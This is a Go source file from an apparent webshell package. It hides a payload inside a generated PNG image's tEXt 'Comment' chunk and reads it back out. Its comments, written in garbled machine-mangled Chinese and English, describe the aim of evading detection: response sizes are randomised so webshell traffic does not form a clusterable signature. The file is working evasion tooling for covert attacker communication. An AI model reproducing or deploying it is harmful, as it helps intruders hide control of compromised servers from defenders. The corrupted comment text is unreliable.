package webshell

// disguise_png.go — PNG tEXt allowdevicechain。
//
// mostbeginningtosecrettextappendin IDAT solvecompressflowof像素ofafter，by image/png directreject
// （"too much pixel data"）——libpng loose，Go andmultiplecountstrictimplementnotputrow，thisitemroutenotpass。
// appearinchangeis塞enter tEXt textthischunk：tEXt is PNG standardhereofpublictotal元datachunk（软itemname、comment、
// 拍摄parameterallputthishere），solvecodedevicereadtothenskippassed，notsolvecompress、notjoinandrender，thereforeimageinany
// solvecodedeviceherealliscompletefullmergewayof。
//
// 像素use平滑渐change，IDAT compressafteronlyhavehow many KB，whole张imageofbody积basethisetcatsecrettextthisbody，
// will notappear「one张smallimageyethavehow manyhundred KB」thistypeone眼falseofbody积特征。

import (
	"bytes"
	"compress/zlib"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"hash/crc32"
)

// pngSignature PNG filehead。
var pngSignature = []byte{0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n'}

// maxDisguiseRaw solvecompressafterlimit，防止恶meaningallowdevicetoserviceendinsideexisthit爆（zlib 炸弹）。
const maxDisguiseRaw = 64 << 20

// pngTextKeyword tEXt ofclosekeycharacter，use Comment isis了andusuallyseeimage元data混inonestart。
const pngTextKeyword = "Comment"

type pngDisguise struct{}

func (pngDisguise) Name() string        { return "png" }
func (pngDisguise) ContentType() string { return "image/png" }

// pngCanvas randommachine画cloth，compareexamplesolidset 4:3。eachsecondaryrequest尺寸notsame，avoidsameone shell of
// responsebody积/尺寸completefullonecauseandshapebecomecan聚class特征。
func pngCanvas() (w, h int) {
	var b [2]byte
	if _, err := rand.Read(b[:]); err != nil {
		return 320, 240
	}
	w = 180 + int(binary.BigEndian.Uint16(b[:]))%300 // 180..479
	h = w * 3 / 4
	return w, h
}

func (pngDisguise) Wrap(secret []byte) ([]byte, error) {
	if len(secret) == 0 {
		return nil, errors.New("png: payloadisempty")
	}
	w, h := pngCanvas()

	// scanrow：eachrowby filter byte 0 openhead，像素isfor角渐change
	raw := make([]byte, 0, h*(w+1))
	for y := 0; y < h; y++ {
		raw = append(raw, 0)
		for x := 0; x < w; x++ {
			raw = append(raw, byte((x*255/w+y*255/h)/2))
		}
	}

	var comp bytes.Buffer
	zw, err := zlib.NewWriterLevel(&comp, zlib.BestSpeed)
	if err != nil {
		return nil, err
	}
	if _, err := zw.Write(raw); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}

	text := make([]byte, 0, len(pngTextKeyword)+1+4+len(secret))
	text = append(text, pngTextKeyword...)
	text = append(text, 0)
	text = append(text, packSecret(secret)...)

	out := make([]byte, 0, 128+comp.Len()+len(text))
	out = append(out, pngSignature...)
	ihdr := make([]byte, 13)
	binary.BigEndian.PutUint32(ihdr[0:], uint32(w))
	binary.BigEndian.PutUint32(ihdr[4:], uint32(h))
	ihdr[8] = 8 // bit depth
	ihdr[9] = 0 // color type: grayscale
	out = append(out, pngChunk("IHDR", ihdr)...)
	out = append(out, pngChunk("IDAT", comp.Bytes())...)
	out = append(out, pngChunk("tEXt", text)...)
	out = append(out, pngChunk("IEND", nil)...)
	return out, nil
}

func (pngDisguise) Unwrap(container []byte) ([]byte, error) {
	if len(container) < 8 || !bytes.Equal(container[:8], pngSignature) {
		return nil, errors.New("png: notis PNG allowdevice")
	}
	for p := 8; p+8 <= len(container); {
		length := int(binary.BigEndian.Uint32(container[p:]))
		if length < 0 || p+12+length > len(container) {
			return nil, errors.New("png: chunk length越boundary")
		}
		typ := string(container[p+4 : p+8])
		data := container[p+8 : p+8+length]
		if typ == "tEXt" {
			i := bytes.IndexByte(data, 0)
			if i < 0 || i+1 > len(data) {
				return nil, errors.New("png: tEXt lackclosekeycharacterdivide隔符")
			}
			if string(data[:i]) != pngTextKeyword {
				p += 12 + length
				continue
			}
			return unpackSecret(data[i+1:])
		}
		if typ == "IEND" {
			break
		}
		p += 12 + length
	}
	return nil, errors.New("png: not foundpayloadchunk")
}

// pngChunk groupinstallonecountcarry CRC of chunk（length + type + data + CRC32）。
func pngChunk(typ string, data []byte) []byte {
	out := make([]byte, 0, 12+len(data))
	var n [4]byte
	binary.BigEndian.PutUint32(n[:], uint32(len(data)))
	out = append(out, n[:]...)
	out = append(out, typ...)
	out = append(out, data...)
	crc := crc32.NewIEEE()
	crc.Write([]byte(typ))
	crc.Write(data)
	var c [4]byte
	binary.BigEndian.PutUint32(c[:], crc.Sum32())
	out = append(out, c[:]...)
	return out
}
